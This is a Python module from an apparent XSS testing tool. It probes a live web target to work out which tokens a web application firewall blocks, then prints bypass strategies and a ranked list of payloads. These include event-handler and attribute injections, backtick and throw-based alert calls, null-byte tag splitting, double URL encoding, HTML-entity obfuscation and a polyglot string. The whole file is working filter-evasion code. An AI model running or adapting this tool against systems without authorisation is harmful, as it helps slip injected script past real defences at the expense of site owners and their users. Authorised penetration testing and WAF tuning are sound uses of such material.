"""WAF/Firewall bypass analysis engine.

This module analyses what filtering rules a WAF or server-side filter
applies to XSS payloads, then generates bypass recommendations and PoCs.
"""

from __future__ import annotations

from urllib.parse import quote, unquote

import requests

from . import config, utils


class WAFBypassAnalyser:
    """Analyses WAF behaviour and produces bypass strategies."""

    def __init__(
        self,
        url: str,
        cookies: dict[str, str] | None = None,
        waf_name: str | None = None,
    ) -> None:
        self.url = url
        self.cookies = cookies or {}
        self.session = utils.build_session(cookies)
        self.base, self.path, self.params = utils.parse_url(url)
        self.waf_name = waf_name or "Unknown"
        self.test_param = next(iter(self.params), "q")

    # ================================================================
    # Probe payloads — each tests whether a specific syntactic element
    # gets blocked by the WAF/filter.
    # ================================================================

    PROBE_TESTS: list[tuple[str, str, str]] = [
        # (name, safe_value, blocked_value)
        ("angle_brackets",   "hello",          "<script>"),
        ("slash",            "hello",          "</script>"),
        ("script_tag",       "hello",          "script"),
        ("javascript_proto", "hello",          "javascript:"),
        ("on_event",         "hello",          "onerror="),
        ("parentheses",      "hello",          "()"),
        ("single_quote",     "hello",          "'"),
        ("double_quote",     "hello",          '"'),
        ("backtick",         "hello",          "`"),
        ("space_in_tag",     "hello",          "<img src=x>"),
        ("svg_tag",          "hello",          "<svg>"),
        ("img_tag",          "hello",          "<img"),
        ("iframe_tag",       "hello",          "<iframe"),
        ("object_tag",       "hello",          "<object"),
        ("alert_call",       "hello",          "alert("),
        ("eval_call",        "hello",          "eval("),
        ("document_cookie",  "hello",          "document.cookie"),
        ("expression",       "hello",          "expression("),
        ("null_byte",        "hello",          "\x00"),
        ("html_comment",     "hello",          "<!--"),
        ("style_tag",        "hello",          "<style>"),
        ("data_uri",         "hello",          "data:text/html"),
        ("url_encode_lt",    "hello",          "%3C"),
        ("unicode_escape",   "hello",          "\\u003C"),
    ]

    # ================================================================
    # Bypass recipes — keyed by what is blocked
    # ================================================================

    def run_analysis(self) -> dict:
        """
        Probe the target to determine what filters are in place,
        then produce bypass PoCs.

        Returns a dict with:
          - blocked_tokens: list of tokens that ARE filtered
          - allowed_tokens: list of tokens that pass
          - bypass_strategies: list of strategy descriptions
          - effective_pocs: list of payloads likely to work
        """
        print(f"\n{'=' * 60}")
        print(f"  WAF Bypass Analysis — {self.waf_name}")
        print(f"{'=' * 60}\n")

        blocked: list[str] = []
        allowed: list[str] = []

        for name, safe_val, blocked_val in self.PROBE_TESTS:
            is_blocked = self._probe_token(safe_val, blocked_val)
            if is_blocked:
                blocked.append(name)
                print(f"  [BLOCKED] {name}")
            else:
                allowed.append(name)
                print(f"  [PASS]    {name}")

        strategies = self._build_strategies(blocked, allowed)
        pocs = self._build_pocs(blocked, allowed)

        return {
            "blocked_tokens": blocked,
            "allowed_tokens": allowed,
            "bypass_strategies": strategies,
            "effective_pocs": pocs,
        }

    # ----------------------------------------------------------
    # Internals
    # ----------------------------------------------------------

    def _probe_token(self, safe_value: str, blocked_value: str) -> bool:
        """Return True if blocked_value triggers a block vs safe_value."""
        params = dict(self.params)

        # Baseline: safe request
        params[self.test_param] = safe_value
        safe_resp = utils.make_request(self.session, self.base, self.path, params)
        if safe_resp is None:
            return False  # can't tell, assume not blocked

        safe_len = len(safe_resp.text)
        safe_status = safe_resp.status_code

        # Test: potentially blocked request
        params[self.test_param] = blocked_value
        test_resp = utils.make_request(self.session, self.base, self.path, params)
        if test_resp is None:
            return True  # connection refused → likely blocked

        test_len = len(test_resp.text)
        test_status = test_resp.status_code

        # Indicators of blocking
        if test_status in (403, 406, 429, 500, 501, 502, 503):
            return True
        if test_len < safe_len * 0.3:
            return True
        # Check if the blocked_value was sanitized out
        if blocked_value not in test_resp.text:
            safe_value_in_test = (safe_value in safe_resp.text)
            if safe_value_in_test and blocked_value not in test_resp.text:
                return True

        return False

    def _build_strategies(self, blocked: list[str], allowed: list[str]) -> list[str]:
        """Generate human-readable bypass strategies based on what's blocked."""
        strategies: list[str] = []

        blocked_set = set(blocked)

        if "script_tag" in blocked_set:
            if "img_tag" not in blocked_set and "svg_tag" not in blocked_set:
                strategies.append(
                    "<script> tag is blocked, but <img> / <svg> are not. "
                    "Use event handlers: '<img src=x onerror=alert(1)>' or '<svg onload=alert(1)>'."
                )
            elif "svg_tag" not in blocked_set:
                strategies.append(
                    "Use SVG-based payloads: '<svg onload=alert(1)>' or "
                    "'<svg><script>alert(1)</script></svg>'."
                )
            elif "iframe_tag" not in blocked_set:
                strategies.append(
                    "Use iframe: '<iframe src=javascript:alert(1)>' or "
                    "'<iframe srcdoc=\"<script>alert(1)</script>\">'."
                )
            else:
                strategies.append(
                    "HTML tags blocked — try event handler injection into existing "
                    "attributes: '\" onmouseover=\"alert(1)' or '\" onclick=\"alert(1)'."
                )

        if "on_event" in blocked_set:
            if "javascript_proto" not in blocked_set:
                strategies.append(
                    "Event handlers blocked — try javascript: protocol: "
                    "'javascript:alert(1)' in href/src attributes."
                )
            else:
                strategies.append(
                    "Event handlers AND javascript: blocked — try encoded event handlers: "
                    "onerror as &#111;nerror or use HTML entities."
                )

        if "angle_brackets" in blocked_set:
            strategies.append(
                "Angle brackets blocked — try injecting into an existing attribute "
                "value using quotes: '\" onmouseover=alert(1) x=\"' or "
                "use URL encoding: %3Cscript%3E."
            )

        if "parentheses" in blocked_set:
            strategies.append(
                "Parentheses filtered — use backtick substitution: "
                "'<img src=x onerror=alert`1`>' or "
                "throw-based: '<script>throw onerror=eval,alert,1</script>'."
            )

        if "single_quote" in blocked_set and "double_quote" not in blocked_set:
            strategies.append(
                "Single quotes filtered but double quotes allowed — "
                "switch to double-quote delimited payloads: '\" onmouseover=\"alert(1)'."
            )

        if "double_quote" in blocked_set and "single_quote" not in blocked_set:
            strategies.append(
                "Double quotes filtered but single quotes allowed — "
                "switch to single-quote delimited payloads: \"' onmouseover='alert(1)'."
            )

        if "space_in_tag" in blocked_set:
            strategies.append(
                "Spaces inside tags blocked — use slash or form feed: "
                "'<img/onerror=alert(1)/src=x>' or '<svg/onload=alert(1)>'."
            )

        if "alert_call" in blocked_set:
            strategies.append(
                "alert() call blocked — use alternative: prompt(1), confirm(1), "
                "or self['alert'](1) / top['alert'](1) to bypass keyword filter."
            )

        if "null_byte" not in blocked_set:
            strategies.append(
                "Null byte not filtered — try: '<scri%00pt>alert(1)</scri%00pt>' "
                "to confuse signature-based WAFs."
            )

        if not strategies:
            if blocked_set:
                strategies.append(
                    "Standard WAF bypass techniques: mixed case (<ScRiPt>), "
                    "HTML entities (&#97;lert), double URL encoding, "
                    "polyglot payloads, and mutation XSS."
                )
            else:
                strategies.append(
                    "No strong filter detected — basic payloads should work. "
                    "If they do not, check client-side sanitization or CSP headers."
                )

        return strategies

    def _build_pocs(self, blocked: list[str], allowed: list[str]) -> list[str]:
        """Select the most promising WAF bypass payloads given the probe results."""
        blocked_set = set(blocked)
        allowed_set = set(allowed)

        pocs: list[str] = []

        # Best payloads depending on what passes through
        if "img_tag" in allowed_set and "on_event" in allowed_set:
            pocs.append("<img src=x onerror=alert(1)>")
            pocs.append("<img/onerror=alert(1) src=x>")

        if "svg_tag" in allowed_set and "on_event" in allowed_set:
            pocs.append("<svg onload=alert(1)>")
            pocs.append("<svg/onload=alert(1)>")

        if "angle_brackets" in allowed_set and "script_tag" in allowed_set:
            pocs.append('<script>alert(1)</script>')
            pocs.append("<ScRiPt>alert(1)</ScRiPt>")

        if "single_quote" in allowed_set:
            pocs.append("' onmouseover='alert(1)")
            pocs.append("' onclick='alert(1)")

        if "double_quote" in allowed_set:
            pocs.append('" onmouseover="alert(1)')
            pocs.append('"><svg onload=alert(1)>')

        if "javascript_proto" in allowed_set:
            pocs.append("javascript:alert(1)")

        if "data_uri" in allowed_set:
            pocs.append("data:text/html,<script>alert(1)</script>")

        if "iframe_tag" in allowed_set:
            pocs.append('<iframe src=javascript:alert(1)>')
            pocs.append('<iframe srcdoc="<script>alert(1)</script>">')

        if "parentheses" not in blocked_set:
            pocs.append("<img src=x onerror=alert`1`>")

        # Advanced bypasses
        if "null_byte" not in blocked_set:
            pocs.append("<scri%00pt>alert(1)</scri%00pt>")

        pocs.append(r"jaVasCript:/*-/*`/*\`/*\'/*\"/**/(1)/*%0D%0A%0d%0a*/"
                    r"</stYle/</titLe/</teXtarEa/</scRipt/--!>"
                    r"\x3csVg/<sVg/oNloAd=alert(1)//>\x3e")

        # If nothing obvious passes, try encoded versions
        if not pocs:
            pocs.extend([
                "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
                "%253Cscript%253Ealert(1)%253C%252Fscript%253E",
                '<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>',
                "&#60;&#115;&#99;&#114;&#105;&#112;&#116;&#62;alert(1)&#60;&#47;&#115;&#99;&#114;&#105;&#112;&#116;&#62;",
            ])

        return pocs

    def print_report(self, analysis: dict) -> None:
        """Print a formatted analysis report."""
        print(f"\n{'=' * 60}")
        print("  WAF Bypass Analysis Report")
        print(f"{'=' * 60}")

        print(f"\n  WAF Identified: {self.waf_name}")
        print(f"  Target: {self.url}")

        blocked = analysis["blocked_tokens"]
        allowed = analysis["allowed_tokens"]
        strategies = analysis["bypass_strategies"]
        pocs = analysis["effective_pocs"]

        print(f"\n  --- Token Filter Summary ---")
        print(f"  Blocked ({len(blocked)}): {', '.join(blocked) if blocked else '(none)'}")
        print(f"  Allowed ({len(allowed)}): {', '.join(allowed) if allowed else '(none)'}")

        print(f"\n  --- Bypass Strategies ---")
        for i, s in enumerate(strategies, 1):
            print(f"  [{i}] {s}")

        print(f"\n  --- Recommended PoCs ({len(pocs)}) ---")
        for i, poc in enumerate(pocs, 1):
            print(f"  [{i}] {poc}")

        print(f"\n{'=' * 60}\n")
